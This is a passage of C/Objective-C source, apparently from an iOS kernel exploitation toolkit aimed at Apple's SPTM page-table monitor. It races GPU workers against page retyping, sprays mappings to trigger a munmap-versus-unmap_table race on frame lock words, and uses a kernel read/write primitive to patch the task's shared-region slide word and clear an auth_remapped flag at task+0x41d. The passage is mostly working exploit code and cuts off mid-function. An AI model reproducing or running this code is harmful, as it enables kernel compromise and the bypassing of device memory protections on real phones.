                           dbg_async_gpu_worker, (void *)(intptr_t)k) == 0)
            ngpu++;
    }
    fl_stage_trace_write("stage=v1.11-gpu-retype-race-start");
    fl_log("v1.11 GPU/retype ASYNC race start: cpu=%d gpu=%d carrierActive=1",
           ncpu, ngpu);
    unsigned long samples = 0, found = 0, lockHigh = 0, typeBad = 0;
    unsigned long type0f = 0, type0b = 0, typeOther = 0;
    uint16_t maxLock = 0, maxHighLock = 0;
    uint64_t badPa[4] = {0,0,0,0}, badLo[4] = {0,0,0,0};
    uint8_t badTy[4] = {0,0,0,0};
    int nBadLog = 0;
    int zeroLogged = 0;
    fl_log("v1.11 phase B: krw_active=%d krw_ready=%d rw=%p plain=%p",
           gFLKRW.active, krw_is_ready() ? 1 : 0, gFL_DebugRWMap,
           gFL_DebugPlainMap);
    uint64_t deadline = fl_now_ns() + 5000000000ULL;
    while (fl_now_ns() < deadline) {
        int pgidx = 0;
        for (int pi = 0; pi < 2; pi++) {
            int pidx = atomic_load_explicit(&gFL_AsyncPageSlot[pi],
                                            memory_order_acquire);
            if (pidx < 0 || (size_t)pidx >= gFL_DebugSize / gPageSize)
                pidx = 0;
            uint64_t va = (uint64_t)(gFL_DebugRWMap +
                                     (size_t)pidx * gPageSize);
            uint64_t pa = 0;
            if (!fl_krw_probe_page_pa(va, &pa, NULL)) continue;
            uint64_t lo = 0;
            if (!fl_krw_fte_raw(pa, &lo, NULL)) continue;
            found++;
            uint16_t w = (uint16_t)(lo & 0xffff);
            uint8_t ty = (uint8_t)((lo >> 16) & 0xff);
            if (w > maxLock) maxLock = w;
            if (w & 0xff00) {
                lockHigh++;
                if (w > maxHighLock) maxHighLock = w;
            }
            if (ty == 0x0f) type0f++;
            else if (ty == 0x0b) type0b++;
            else {
                typeOther++;
                typeBad++;
                if (nBadLog < 4) {
                    badPa[nBadLog] = pa;
                    badLo[nBadLog] = lo;
                    badTy[nBadLog] = ty;
                    nBadLog++;
                }
            }
        }
        samples++;
        if (found == 0 && !zeroLogged && samples >= 1000) {
            zeroLogged = 1;
            fl_log("v1.11 phase B: found=0 after %lu samples "
                   "krw_active=%d ready=%d rw=%p plain=%p page=%d",
                   samples, gFLKRW.active, krw_is_ready() ? 1 : 0,
                   gFL_DebugRWMap, gFL_DebugPlainMap, pgidx);
        }
        if ((samples & 0x3ffu) == 0) __asm__ volatile("yield");
    }
    atomic_store_explicit(&gFL_Stop, 1, memory_order_release);
    fl_log("v1.11 post-race: workers stopped; suspending carrier first");
    int sus2 = krw_suspend();
    fl_log("v1.11 post-race: carrier suspended rc=%d", sus2);
    unsigned long cpuIters = atomic_load(&gFL_AsyncCpuIters);
    unsigned long pwriteOk = atomic_load(&gFL_AsyncPwriteOk);
    unsigned long refaultOk = atomic_load(&gFL_AsyncRefaultOk);
    unsigned long sigbus = atomic_load(&gFL_AsyncSigbus);
    unsigned long gpuIters = atomic_load(&gFL_AsyncGpuIters);
    unsigned long primeOk = atomic_load(&gFL_AsyncPrimeOk);
    unsigned long primeFail = atomic_load(&gFL_AsyncPrimeFail);
    unsigned long writesOk = atomic_load(&gFL_AsyncWritesOk);
    unsigned long changed = atomic_load(&gFL_AsyncChanged);
    unsigned long restored = atomic_load(&gFL_AsyncRestored);
    unsigned long rwMarker = atomic_load(&gFL_AsyncReadWriteMarker);
    unsigned long rwOrig = atomic_load(&gFL_AsyncReadWriteOrig);
    unsigned long rwOther = atomic_load(&gFL_AsyncReadWriteOther);
    unsigned long rsOrig = atomic_load(&gFL_AsyncReadRestoreOrig);
    unsigned long rsMarker = atomic_load(&gFL_AsyncReadRestoreMarker);
    unsigned long rsOther = atomic_load(&gFL_AsyncReadRestoreOther);
    fl_log("v1.11 ASYNC GPU/RETYPE RACE DONE: samples=%lu found=%lu "
           "maxLock=0x%04x maxHighLock=0x%04x lockHigh=%lu t0f=%lu t0b=%lu "
           "tOther=%lu typeBad=%lu cpuIters=%lu pwrite=%lu refault=%lu "
           "sigbus=%lu gpu=%lu primeOk=%lu primeFail=%lu writesOk=%lu "
           "changed=%lu restored=%lu rwMarker=%lu rwOrig=%lu rwOther=%lu "
           "rsOrig=%lu rsMarker=%lu rsOther=%lu gpuDeallocs=%lu "
           "unpinRetries=%lu unpinMaxUs=%lu unpinTimeouts=%lu suspend2=%d",
           samples, found, maxLock, maxHighLock, lockHigh, type0f, type0b,
           typeOther, typeBad, cpuIters, pwriteOk, refaultOk, sigbus, gpuIters,
           primeOk, primeFail, writesOk, changed, restored,
           rwMarker, rwOrig, rwOther, rsOrig, rsMarker, rsOther,
           atomic_load(&gFL_AsyncGpuDeallocs[0]) +
           atomic_load(&gFL_AsyncGpuDeallocs[1]),
           atomic_load(&gFL_AsyncUnpinRetries),
           atomic_load(&gFL_AsyncUnpinMaxUs),
           atomic_load(&gFL_AsyncUnpinTimeouts), sus2);
    for (int oi = 0; oi < 256; oi++) {
        unsigned long rw = atomic_load(&gFL_AsyncOtherPageWrite[oi]);
        unsigned long rs = atomic_load(&gFL_AsyncOtherPageRestore[oi]);
        if (rw || rs)
            fl_log("v1.11 otherPage page=%d rwOther=%lu rsOther=%lu",
                   oi, rw, rs);
    }
    for (int bi = 0; bi < nBadLog; bi++)
        fl_log("v1.11 badData[%d]: pa=0x%llx lo=0x%016llx type=0x%02x",
               bi, (unsigned long long)badPa[bi],
               (unsigned long long)badLo[bi], (unsigned)badTy[bi]);
    fl_stage_trace_write("stage=v1.11-async-gpu-retype-race-done");
    for (;;) __asm__ volatile("yield");
}

static void fl_lockword_probe(void)
{
#if SPTM_FL_HAVE_TERMINUS
    if (!gFLKRW.active || !gFLKRW.fte_ready || !gFLKRW.pmap_ready ||
        !gPageSize) {
        fl_log("v1.11 lockword probe: skipped krw=%d fte=%d pmap=%d pg=%zu",
               gFLKRW.active ? 1 : 0, gFLKRW.fte_ready ? 1 : 0,
               gFLKRW.pmap_ready ? 1 : 0, gPageSize);
        return;
    }
    fl_stage_trace_write("stage=v1.11-maptable-pivot-enter");
    fl_maptable_pivot_probe();
    return;
    const size_t pg = gPageSize;
    fl_stage_trace_write("stage=v1.11-lockword-probe-start");

    // ---- A. Natural high-byte sampler on 128 aliases in one 2MB twig ----
    enum { LW_N = 128 };
    const size_t total = (size_t)LW_N * pg;
    const size_t align = 2u * 1024u * 1024u;
    const size_t reserve = total + align;
    uint8_t *res = mmap(NULL, reserve, PROT_NONE,
                        MAP_PRIVATE | MAP_ANON, -1, 0);
    if (res != MAP_FAILED) {
        uintptr_t al = ((uintptr_t)res + (align - 1)) & ~(uintptr_t)(align - 1);
        uint8_t *base = (uint8_t *)al;
        NSString *path = [NSTemporaryDirectory()
            stringByAppendingPathComponent:@"sptm-lw-alias"];
        int fd = open(path.fileSystemRepresentation,
                      O_RDWR | O_CREAT | O_TRUNC, 0600);
        if (fd >= 0) {
            uint8_t *buf = calloc(1, pg);
            if (buf) {
                for (size_t i = 0; i < pg; i += 4096)
                    buf[i] = (uint8_t)(0x30 + (i >> 12));
                (void)pwrite(fd, buf, pg, 0);
                free(buf);
            }
            int mapped = 0, firstErr = 0;
            for (int i = 0; i < LW_N; i++) {
                void *r = mmap(base + (size_t)i * pg, pg,
                               PROT_READ | PROT_WRITE,
                               MAP_SHARED | MAP_FIXED, fd, 0);
                if (r == MAP_FAILED) {
                    firstErr = errno;
                    break;
                }
                mapped++;
            }
            fl_log("v1.11 lockword natural: mapped=%d/%d firstErr=%d base=%p",
                   mapped, LW_N, firstErr, base);
            if (mapped == LW_N) {
                for (int i = 0; i < LW_N; i++) {
                    volatile uint8_t x = base[(size_t)i * pg];
                    base[(size_t)i * pg] = x;
                }
                uint64_t pa0 = 0, leaf0 = 0, pa1 = 0, leaf1 = 0;
                uint64_t paN = 0, leafN = 0;
                bool ok0 = fl_krw_probe_page_pa((uint64_t)base,
                                                &pa0, &leaf0);
                bool ok1 = fl_krw_probe_page_pa((uint64_t)(base + pg),
                                                &pa1, &leaf1);
                bool okN = fl_krw_probe_page_pa(
                    (uint64_t)(base + (size_t)(LW_N - 1) * pg),
                    &paN, &leafN);
                bool samePa = ok0 && ok1 && okN &&
                              pa0 == pa1 && pa0 == paN;
                bool sameLeaf = ok0 && ok1 && okN &&
                                leaf0 == leaf1 && leaf0 == leafN;
                fl_log("v1.11 lockword natural: pa0=0x%llx pa1=0x%llx "
                       "paN=0x%llx samePa=%d leaf0=0x%llx sameLeaf=%d",
                       (unsigned long long)pa0, (unsigned long long)pa1,
                       (unsigned long long)paN, samePa ? 1 : 0,
                       (unsigned long long)leaf0, sameLeaf ? 1 : 0);
                if (ok0) {
                    uint64_t lo = 0, hi = 0;
                    if (fl_krw_fte_raw(pa0, &lo, &hi))
                        fl_log("v1.11 lockword natural: data FTE lo=0x%016llx "
                               "hi=0x%016llx type=0x%02x(%s) flags=0x%02x "
                               "lock=0x%04x",
                               (unsigned long long)lo,
                               (unsigned long long)hi,
                               (unsigned)((lo >> 16) & 0xff),
                               fl_fte_type_name((uint8_t)((lo >> 16) & 0xff)),
                               (unsigned)((lo >> 24) & 0xff),
                               (unsigned)(lo & 0xffff));
                    if (sameLeaf && fl_krw_fte_raw(leaf0, &lo, &hi))
                        fl_log("v1.11 lockword natural: leaf FTE lo=0x%016llx "
                               "hi=0x%016llx type=0x%02x(%s) lock=0x%04x",
                               (unsigned long long)lo,
                               (unsigned long long)hi,
                               (unsigned)((lo >> 16) & 0xff),
                               fl_fte_type_name((uint8_t)((lo >> 16) & 0xff)),
                               (unsigned)(lo & 0xffff));

                    memset(&gFL_Lw, 0, sizeof(gFL_Lw));
                    atomic_store(&gFL_Lw.dataPa, samePa ? pa0 : 0);
                    atomic_store(&gFL_Lw.leafPa, sameLeaf ? leaf0 : 0);
                    pthread_t sthr;
                    bool started = pthread_create(&sthr, NULL,
                                                  fl_lw_sampler,
                                                  &gFL_Lw) == 0;

                    int okA = 0, errA = 0;
                    for (int i = 0; i < 300; i++) {
                        if (mprotect(base, total, PROT_READ) == 0 &&
                            mprotect(base, total,
                                     PROT_READ | PROT_WRITE) == 0)
                            okA++;
                        else if (!errA) errA = errno;
                    }
                    unsigned long smpA = atomic_load(&gFL_Lw.samples);
                    uint32_t dmaxA = atomic_load(&gFL_Lw.dataMax);
                    uint32_t lmaxA = atomic_load(&gFL_Lw.leafMax);
                    unsigned long dhiA = atomic_load(&gFL_Lw.dataHigh);
                    unsigned long lhiA = atomic_load(&gFL_Lw.leafHigh);

                    int okB = 0, errB = 0;
                    for (int i = 0; i < 100; i++) {
                        if (mprotect(base, total, PROT_NONE) == 0 &&
                            mprotect(base, total,
                                     PROT_READ | PROT_WRITE) == 0)
                            okB++;
                        else if (!errB) errB = errno;
                    }
                    unsigned long smpB = atomic_load(&gFL_Lw.samples);
                    uint32_t dmaxB = atomic_load(&gFL_Lw.dataMax);
                    uint32_t lmaxB = atomic_load(&gFL_Lw.leafMax);
                    unsigned long dhiB = atomic_load(&gFL_Lw.dataHigh);
                    unsigned long lhiB = atomic_load(&gFL_Lw.leafHigh);

                    // Phase C: pwrite same file page while 128 aliases map it.
                    fl_log("v1.11 lockword natural: phase C pwrite start");
                    atomic_store(&gFL_Lw.dataMax, 0);
                    atomic_store(&gFL_Lw.leafMax, 0);
                    atomic_store(&gFL_Lw.dataHigh, 0);
                    atomic_store(&gFL_Lw.leafHigh, 0);
                    uint8_t *srcbuf = calloc(1, pg);
                    if (srcbuf)
                        memcpy(srcbuf, base, pg);
                    int pwok = 0, pwerr = 0;
                    for (int i = 0; i < 20; i++) {
                        ssize_t pw = pwrite(fd, srcbuf ? srcbuf : base, pg, 0);
                        if (pw == (ssize_t)pg) pwok++;
                        else if (!pwerr) pwerr = errno;
                    }
                    int pfs = fsync(fd);
                    free(srcbuf);
                    unsigned long smpC = atomic_load(&gFL_Lw.samples);
                    uint32_t dmaxC = atomic_load(&gFL_Lw.dataMax);
                    uint32_t lmaxC = atomic_load(&gFL_Lw.leafMax);
                    unsigned long dhiC = atomic_load(&gFL_Lw.dataHigh);
                    unsigned long lhiC = atomic_load(&gFL_Lw.leafHigh);

                    // Phase D: msync invalidate across all aliases.
                    fl_log("v1.11 lockword natural: phase D msync start");
                    atomic_store(&gFL_Lw.dataMax, 0);
                    atomic_store(&gFL_Lw.leafMax, 0);
                    atomic_store(&gFL_Lw.dataHigh, 0);
                    atomic_store(&gFL_Lw.leafHigh, 0);
                    int msok = 0, mserr = 0;
                    for (int i = 0; i < 20; i++) {
                        if (msync(base, total, MS_INVALIDATE) == 0) msok++;
                        else if (!mserr) mserr = errno;
                    }
                    unsigned long smpD = atomic_load(&gFL_Lw.samples);
                    uint32_t dmaxD = atomic_load(&gFL_Lw.dataMax);
                    uint32_t lmaxD = atomic_load(&gFL_Lw.leafMax);
                    unsigned long dhiD = atomic_load(&gFL_Lw.dataHigh);
                    unsigned long lhiD = atomic_load(&gFL_Lw.leafHigh);

                    // Phase E: madvise DONTNEED + refault all aliases.
                    fl_log("v1.11 lockword natural: phase E madvise start");
                    atomic_store(&gFL_Lw.dataMax, 0);
                    atomic_store(&gFL_Lw.leafMax, 0);
                    atomic_store(&gFL_Lw.dataHigh, 0);
                    atomic_store(&gFL_Lw.leafHigh, 0);
                    int advok = 0, adverr = 0;
                    for (int i = 0; i < 5; i++) {
                        if (madvise(base, total, MADV_DONTNEED) != 0) {
                            if (!adverr) adverr = errno;
                            break;
                        }
                        for (int j = 0; j < LW_N; j++) {
                            volatile uint8_t xv = base[(size_t)j * pg];
                            (void)xv;
                        }
                        advok++;
                    }
                    unsigned long smpE = atomic_load(&gFL_Lw.samples);
                    uint32_t dmaxE = atomic_load(&gFL_Lw.dataMax);
                    uint32_t lmaxE = atomic_load(&gFL_Lw.leafMax);
                    unsigned long dhiE = atomic_load(&gFL_Lw.dataHigh);
                    unsigned long lhiE = atomic_load(&gFL_Lw.leafHigh);

                    atomic_store(&gFL_Lw.stop, 1);
                    if (started) pthread_join(sthr, NULL);
                    fl_log("v1.11 lockword natural: mprotect RO/RW ok=%d err=%d "
                           "samples=%lu dataMax=0x%04x dataHigh=%lu "
                           "leafMax=0x%04x leafHigh=%lu",
                           okA, errA, smpA, dmaxA, dhiA, lmaxA, lhiA);
                    fl_log("v1.11 lockword natural: mprotect NONE/RW ok=%d err=%d "
                           "samples=%lu dataMax=0x%04x dataHigh=%lu "
                           "leafMax=0x%04x leafHigh=%lu",
                           okB, errB, smpB, dmaxB, dhiB, lmaxB, lhiB);
                    fl_log("v1.11 lockword natural: pwrite ok=%d err=%d fsync=%d "
                           "samples=%lu dataMax=0x%04x dataHigh=%lu "
                           "leafMax=0x%04x leafHigh=%lu",
                           pwok, pwerr, pfs, smpC, dmaxC, dhiC, lmaxC, lhiC);
                    fl_log("v1.11 lockword natural: msync ok=%d err=%d "
                           "samples=%lu dataMax=0x%04x dataHigh=%lu "
                           "leafMax=0x%04x leafHigh=%lu",
                           msok, mserr, smpD, dmaxD, dhiD, lmaxD, lhiD);
                    fl_log("v1.11 lockword natural: madvise ok=%d err=%d "
                           "samples=%lu dataMax=0x%04x dataHigh=%lu "
                           "leafMax=0x%04x leafHigh=%lu",
                           advok, adverr, smpE, dmaxE, dhiE, lmaxE, lhiE);
                    uint64_t flo = 0, fhi = 0;
                    if (fl_krw_fte_raw(pa0, &flo, &fhi))
                        fl_log("v1.11 lockword natural: final data lock=0x%04x",
                               (unsigned)(flo & 0xffff));
                }
            }
            close(fd);
            unlink(path.fileSystemRepresentation);
        } else {
            fl_log("v1.11 lockword natural: temp open failed errno=%d", errno);
        }
        munmap(res, reserve);
    } else {
        fl_log("v1.11 lockword natural: reserve mmap failed errno=%d", errno);
    }

    // ---- A2. Single 2MB VMA: one pmap_protect over 128 resident PTEs ----
    {
        const size_t vmaSize = 2u * 1024u * 1024u;
        const size_t vreserve = vmaSize + align;
        uint8_t *vres = mmap(NULL, vreserve, PROT_NONE,
                             MAP_PRIVATE | MAP_ANON, -1, 0);
        if (vres == MAP_FAILED) {
            fl_log("v1.11 lockword vma: reserve mmap failed errno=%d", errno);
        } else {
            uintptr_t val = ((uintptr_t)vres + (align - 1)) &
                            ~(uintptr_t)(align - 1);
            uint8_t *vbase = (uint8_t *)val;
            void *vr = mmap(vbase, vmaSize, PROT_READ | PROT_WRITE,
                            MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (vr == MAP_FAILED) {
                fl_log("v1.11 lockword vma: map 2MB failed errno=%d", errno);
            } else {
                for (size_t off = 0; off < vmaSize; off += pg)
                    vbase[off] = (uint8_t)(0x40 + ((off >> 14) & 0x3f));
                fl_barrier();
                uint64_t vpa0 = 0, vleaf0 = 0, vpa1 = 0, vleaf1 = 0;
                bool vok0 = fl_krw_probe_page_pa((uint64_t)vbase,
                                                 &vpa0, &vleaf0);
                bool vok1 = fl_krw_probe_page_pa(
                    (uint64_t)(vbase + vmaSize - pg), &vpa1, &vleaf1);
                bool vsameLeaf = vok0 && vok1 && vleaf0 == vleaf1;
                uint64_t vlo = 0, vhi = 0;
                if (vok0 && fl_krw_fte_raw(vleaf0, &vlo, &vhi))
                    fl_log("v1.11 lockword vma: leafPa=0x%llx sameLeaf=%d "
                           "type=0x%02x(%s) lock=0x%04x",
                           (unsigned long long)vleaf0,
                           vsameLeaf ? 1 : 0,
                           (unsigned)((vlo >> 16) & 0xff),
                           fl_fte_type_name((uint8_t)((vlo >> 16) & 0xff)),
                           (unsigned)(vlo & 0xffff));
                if (vok0) {
                    memset(&gFL_Lw, 0, sizeof(gFL_Lw));
                    atomic_store(&gFL_Lw.dataPa, vpa0);
                    atomic_store(&gFL_Lw.leafPa,
                                 vsameLeaf ? vleaf0 : 0);
                    pthread_t vsthr;
                    bool vstarted = pthread_create(&vsthr, NULL,
                                                   fl_lw_sampler,
                                                   &gFL_Lw) == 0;
                    int vok = 0, verr = 0;
                    for (int i = 0; i < 300; i++) {
                        if (mprotect(vbase, vmaSize, PROT_READ) == 0 &&
                            mprotect(vbase, vmaSize,
                                     PROT_READ | PROT_WRITE) == 0)
                            vok++;
                        else if (!verr) verr = errno;
                    }
                    unsigned long vsmp = atomic_load(&gFL_Lw.samples);
                    uint32_t vdmax = atomic_load(&gFL_Lw.dataMax);
                    uint32_t vlmax = atomic_load(&gFL_Lw.leafMax);
                    unsigned long vdhi = atomic_load(&gFL_Lw.dataHigh);
                    unsigned long vlhi = atomic_load(&gFL_Lw.leafHigh);
                    int vok2 = 0, verr2 = 0;
                    for (int i = 0; i < 100; i++) {
                        if (mprotect(vbase, vmaSize, PROT_NONE) == 0 &&
                            mprotect(vbase, vmaSize,
                                     PROT_READ | PROT_WRITE) == 0)
                            vok2++;
                        else if (!verr2) verr2 = errno;
                    }
                    unsigned long vsmp2 = atomic_load(&gFL_Lw.samples);
                    uint32_t vdmax2 = atomic_load(&gFL_Lw.dataMax);
                    uint32_t vlmax2 = atomic_load(&gFL_Lw.leafMax);
                    unsigned long vdhi2 = atomic_load(&gFL_Lw.dataHigh);
                    unsigned long vlhi2 = atomic_load(&gFL_Lw.leafHigh);
                    atomic_store(&gFL_Lw.stop, 1);
                    if (vstarted) pthread_join(vsthr, NULL);
                    fl_log("v1.11 lockword vma: RO/RW ok=%d err=%d "
                           "samples=%lu dataMax=0x%04x dataHigh=%lu "
                           "leafMax=0x%04x leafHigh=%lu",
                           vok, verr, vsmp, vdmax, vdhi, vlmax, vlhi);
                    fl_log("v1.11 lockword vma: NONE/RW ok=%d err=%d "
                           "samples=%lu dataMax=0x%04x dataHigh=%lu "
                           "leafMax=0x%04x leafHigh=%lu",
                           vok2, verr2, vsmp2, vdmax2, vdhi2,
                           vlmax2, vlhi2);
                }
            }
            munmap(vres, vreserve);
        }
    }

    // ---- A2c. Concurrent dual-page madvise batch test ----
    fl_stage_trace_write("stage=v1.11-dualmadv-start");
    {
        enum { DP_N = 64 };
        const size_t dpSize = (size_t)(DP_N * 2) * pg;
        const size_t dpReserve = dpSize + align;
        uint8_t *dres = mmap(NULL, dpReserve, PROT_NONE,
                             MAP_PRIVATE | MAP_ANON, -1, 0);
        if (dres != MAP_FAILED) {
            fl_stage_trace_write("stage=v1.11-dualmadv-reserved");
            uintptr_t dal = ((uintptr_t)dres + (align - 1)) &
                            ~(uintptr_t)(align - 1);
            uint8_t *dbase = (uint8_t *)dal;
            NSString *pa = [NSTemporaryDirectory()
                stringByAppendingPathComponent:@"sptm-lw-dual-a"];
            NSString *pb = [NSTemporaryDirectory()
                stringByAppendingPathComponent:@"sptm-lw-dual-b"];
            int fda = open(pa.fileSystemRepresentation,
                           O_RDWR | O_CREAT | O_TRUNC, 0600);
            int fdb = open(pb.fileSystemRepresentation,
                           O_RDWR | O_CREAT | O_TRUNC, 0600);
            if (fda >= 0 && fdb >= 0) {
                fl_stage_trace_write("stage=v1.11-dualmadv-opened");
                uint8_t *tmp = calloc(1, pg);
                if (tmp) {
                    memset(tmp, 0x41, pg);
                    (void)pwrite(fda, tmp, pg, 0);
                    memset(tmp, 0x42, pg);
                    (void)pwrite(fdb, tmp, pg, 0);
                    free(tmp);
                }
                int dmapped = 0, dmerr = 0;
                for (int i = 0; i < DP_N * 2; i++) {
                    int fd = (i < DP_N) ? fda : fdb;
                    void *r = mmap(dbase + (size_t)i * pg, pg,
                                   PROT_READ | PROT_WRITE,
                                   MAP_SHARED | MAP_FIXED, fd, 0);
                    if (r == MAP_FAILED) { dmerr = errno; break; }
                    dbase[(size_t)i * pg] = (uint8_t)(i & 0x3f);
                    dmapped++;
                }
                {
                    char tr[128];
                    snprintf(tr, sizeof(tr),
                        "stage=v1.11-dualmadv-mapped=%d/%d err=%d",
                        dmapped, DP_N * 2, dmerr);
                    fl_stage_trace_write(tr);
                }
                if (dmapped == DP_N * 2) {
                    fl_stage_trace_write("stage=v1.11-dualmadv-probes-start");
                    uint64_t a0 = 0, a1 = 0, b0 = 0, b1 = 0;
                    uint64_t la0 = 0, la1 = 0, lb0 = 0, lb1 = 0;
                    (void)fl_krw_probe_page_pa((uint64_t)dbase, &a0, &la0);
                    (void)fl_krw_probe_page_pa(
                        (uint64_t)(dbase + (DP_N - 1) * pg), &a1, &la1);
                    (void)fl_krw_probe_page_pa(
                        (uint64_t)(dbase + DP_N * pg), &b0, &lb0);
                    (void)fl_krw_probe_page_pa(
                        (uint64_t)(dbase + (2 * DP_N - 1) * pg), &b1, &lb1);
                    bool sameA = a0 && a0 == a1;
                    bool sameB = b0 && b0 == b1;
                    bool sameLeaf = la0 && la0 == la1 &&
                                    la0 == lb0 && la0 == lb1;
                    fl_log("v1.11 lockword dual: paA=0x%llx paB=0x%llx "
                           "sameA=%d sameB=%d leaf=0x%llx sameLeaf=%d",
                           (unsigned long long)a0, (unsigned long long)b0,
                           sameA ? 1 : 0, sameB ? 1 : 0,
                           (unsigned long long)la0, sameLeaf ? 1 : 0);
                    fl_stage_trace_write("stage=v1.11-dualmadv-probes-done");
                    if (sameA && sameB && sameLeaf && a0 != b0) {
                        // v0.26: skip the dual sequential madvise+sampler
                        // pre-test (already validated in v0.23). Go straight to
                        // the race/reentry setup to avoid extra threads/KRW
                        // activity before the forced reentry.
                        fl_install_sigbus_recovery();
                        fl_stage_trace_write("stage=v1.11-dualmadv-seq-skipped");

                        // Munmap-vs-unmap_table race: when the leaf frame lock
                        // word is 0xHH00 during overlapping batches, unmap the
                        // whole 2MB twig so sptm_unmap_table's exclusive cash
                        // runs against it.
                        enum { PAIRS = 8, RACE_ALIASES = 64 };
                        const size_t raceVas = (size_t)PAIRS * 2 * RACE_ALIASES;
                        const size_t raceBytes = raceVas * pg;
                        NSString *rpath = [NSTemporaryDirectory()
                            stringByAppendingPathComponent:@"sptm-lw-race"];
                        int rfd = open(rpath.fileSystemRepresentation,
                                       O_RDWR | O_CREAT | O_TRUNC, 0600);
                        if (rfd >= 0) {
                            uint8_t *rbuf = calloc(1, (size_t)PAIRS * 2 * pg);
                            if (rbuf) {
                                for (size_t i = 0; i < (size_t)PAIRS * 2 * pg;
                                     i += 4096)
                                    rbuf[i] = (uint8_t)(i >> 12);
                                (void)pwrite(rfd, rbuf,
                                             (size_t)PAIRS * 2 * pg, 0);
                                free(rbuf);
                            }
                        }
                        fl_stage_trace_write("stage=v1.11-race-rfd-ready");
                        uint16_t bestLock = 0;
                        int raced = 0, attemptsRun = 0, reclaimedCount = 0;
                        fl_stage_trace_write("stage=v1.11-srscan-start");
                        uint64_t srTask = fl_krw_current_task();
                        uint64_t srSlideOff = 0;
                        uint32_t srOrigSlide = 0, srWords[4] = {0};
                        bool srPatched = false;
                        uint8_t srAuthOrig = 0xff;
                        if (fl_krw_find_slide_word(srTask, &srSlideOff,
                                                   &srOrigSlide, srWords)) {
                            fl_stage_trace_write("stage=v1.11-srscan-done");
                            uint32_t minus1 = 0xffffffffu;
                            if (krw_kwritebuf(srSlideOff, &minus1,
                                              sizeof(minus1)) == KRWStatusOK) {
                                uint32_t chk = 0;
                                uint64_t rv = 0;
                                if (fl_krw_rd64(srSlideOff & ~7ULL, &rv)) {
                                    chk = (srSlideOff & 4)
                                        ? (uint32_t)(rv >> 32)
                                        : (uint32_t)rv;
                                }
                                srPatched = (chk == 0xffffffffu);
                            }
                        }
                        fl_log("v1.11 srreentry: patched=%d task=0x%llx "
                               "slideOff=0x%llx orig=0x%08x",
                               srPatched ? 1 : 0,
                               (unsigned long long)srTask,
                               (unsigned long long)srSlideOff, srOrigSlide);
                        bool srAuthCleared = false;
                        uint8_t srAuthVer = 0xff;
                        if (srTask &&
                            krw_kreadbuf(srTask + 0x41d, &srAuthOrig, 1) ==
                                KRWStatusOK) {
                            if (srAuthOrig != 0) {
                                uint8_t zero = 0;
                                if (krw_kwritebuf(srTask + 0x41d, &zero, 1) ==
                                        KRWStatusOK &&
                                    krw_kreadbuf(srTask + 0x41d, &srAuthVer, 1) ==
                                        KRWStatusOK) {
                                    srAuthCleared = (srAuthVer == 0);
                                }
                            } else {
                                srAuthVer = srAuthOrig;
                            }
                        }
                        fl_log("v1.11 srreentry: auth_remapped@task+0x41d "
                               "orig=%u cleared=%d ver=%u",
                               (unsigned)srAuthOrig, srAuthCleared ? 1 : 0,
                               (unsigned)srAuthVer);
                        {
                            char tr[160];
                            snprintf(tr, sizeof(tr),
                                "stage=v1.11-sr-patched=%d rel=0x%llx orig=0x%08x "
                                "authOrig=%u authClear=%d",
                                srPatched ? 1 : 0,
                                (unsigned long long)(srSlideOff - srTask),
                                srOrigSlide, (unsigned)srAuthOrig,
                                srAuthCleared ? 1 : 0);
                            fl_stage_trace_write(tr);
                        }
                        // v1.11: no shared-region reentry; restore the task
                        // fields immediately so the process stays healthy.
                        if (srPatched && srSlideOff) {
                            (void)krw_kwritebuf(srSlideOff, &srOrigSlide,
                                                sizeof(srOrigSlide));
                        }
                        if (srAuthCleared && srTask) {
                            uint8_t one = srAuthOrig;
                            (void)krw_kwritebuf(srTask + 0x41d, &one, 1);
                        }
                        bool srRestored = srPatched;
                        srPatched = false;
                        srAuthCleared = false;
                        fl_log("v1.11 sr fields restored=%d (no reentry path)",
                               srRestored ? 1 : 0);
                        for (int attempt = 0; attempt < 6; attempt++) {
                            attemptsRun++;
                            {
                                char tr[96];
                                snprintf(tr, sizeof(tr),
                                    "stage=v1.11-race-attempt=%d-start", attempt);
                                fl_stage_trace_write(tr);
                            }
                            // Fresh aligned reservation per attempt; never
                            // MAP_FIXED over an unreserved hole.
                            const size_t twigAlign = 32u * 1024u * 1024u;
                            const size_t raceReserve = 64u * 1024u * 1024u;
                            uint8_t *ares = mmap(NULL, raceReserve, PROT_NONE,
                                                 MAP_PRIVATE | MAP_ANON, -1, 0);
                            if (ares == MAP_FAILED) {
                                fl_log("v1.11 race: attempt=%d reserve failed errno=%d",
                                       attempt, errno);
                                break;
                            }
                            uintptr_t aal = ((uintptr_t)ares + (twigAlign - 1)) &
                                            ~(uintptr_t)(twigAlign - 1);
                            uint8_t *abase = (uint8_t *)aal;
                            int mp = 0;
                            if (rfd < 0) { fl_log("v1.11 race: rfd invalid"); break; }
                            for (size_t i = 0; i < raceVas; i++) {
                                int pair = (int)(i / (2 * RACE_ALIASES));
                                size_t rem = i % (2 * RACE_ALIASES);
                                int half = (int)(rem / RACE_ALIASES);
                                int pgidx = pair * 2 + half;
                                void *r = mmap(abase + i * pg, pg,
                                               PROT_READ | PROT_WRITE,
                                               MAP_SHARED | MAP_FIXED, rfd,
                                               (off_t)pgidx * (off_t)pg);
                                if (r == MAP_FAILED) break;
                                abase[i * pg] = (uint8_t)(i & 0xff);
                                mp++;
                            }
                            if ((size_t)mp != raceVas) {
                                fl_log("v1.11 race: attempt=%d remap=%d/%zu failed",
                                       attempt, mp, raceVas);
                                break;
                            }
                            uint64_t la = 0, ma = 0;
                            if (!fl_krw_find_leaf_table((uint64_t)abase,
                                                        &ma, &la)) {
                                fl_log("v1.11 race: attempt=%d leaf walk failed",
                                       attempt);
                                break;
                            }
                            uint64_t ra = gFLKRW.root_pa;
                            // Pre-create a 32MB anon arena whose leaf tables
                            // already exist before the race.
                            size_t sprayN = 2048;
                            size_t arenaSize = sprayN * pg;
                            uint8_t *arena = mmap(NULL, arenaSize,
                                PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANON, -1, 0);
                            if (arena != MAP_FAILED) {
                                for (size_t tw = 0;
                                     tw * (2u * 1024u * 1024u) < arenaSize;
                                     tw++) {
                                    size_t o = tw * (2u * 1024u * 1024u);
                                    arena[o] = 0x11;
                                }
                                fl_barrier();
                            }
                            uint8_t *marker = mmap(NULL, pg,
                                PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANON, -1, 0);
                            uint64_t markerPa = 0, markerPte = 0;
                            uint64_t patPte = 0;
                            if (marker != MAP_FAILED) {
